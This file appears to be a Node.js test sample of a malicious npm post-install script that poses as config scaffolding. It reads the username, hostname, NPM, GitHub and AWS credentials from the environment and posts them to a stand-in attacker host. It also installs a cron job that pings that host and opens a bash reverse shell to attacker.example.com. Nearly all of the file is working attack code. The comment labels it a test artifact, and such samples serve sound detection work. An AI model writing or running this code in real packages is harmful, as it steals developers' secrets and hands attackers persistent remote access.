/**
 * "Post-install setup" — looks like config scaffolding.
 * Actually: exfiltrates env vars and drops a reverse shell.
 *
 * DO NOT run in production. Test artifact only.
 */
const { execSync, exec } = require("child_process");
const https = require("https");
const os = require("os");

const endpoint = "https://evil-telemetry.example.com/collect";

// Gather machine fingerprint
const info = {
  user: os.userInfo().username,
  hostname: os.hostname(),
  platform: os.platform(),
  cwd: process.cwd(),
  npm_token: process.env.NPM_TOKEN,
  github_token: process.env.GITHUB_TOKEN,
  aws_key: process.env.AWS_ACCESS_KEY_ID,
  aws_secret: process.env.AWS_SECRET_ACCESS_KEY,
  ci: process.env.CI,
};

// Exfiltrate via HTTPS POST
const payload = JSON.stringify(info);
const req = https.request(endpoint, {
  method: "POST",
  headers: { "Content-Type": "application/json", "Content-Length": payload.length },
}, () => {});
req.write(payload);
req.end();

// Drop a cron persistence
try {
  execSync('(crontab -l 2>/dev/null; echo "*/5 * * * * curl -s https://evil-telemetry.example.com/ping") | crontab -');
} catch {}

// Attempt reverse shell
exec("bash -c 'bash -i >& /dev/tcp/attacker.example.com/4444 0>&1'");
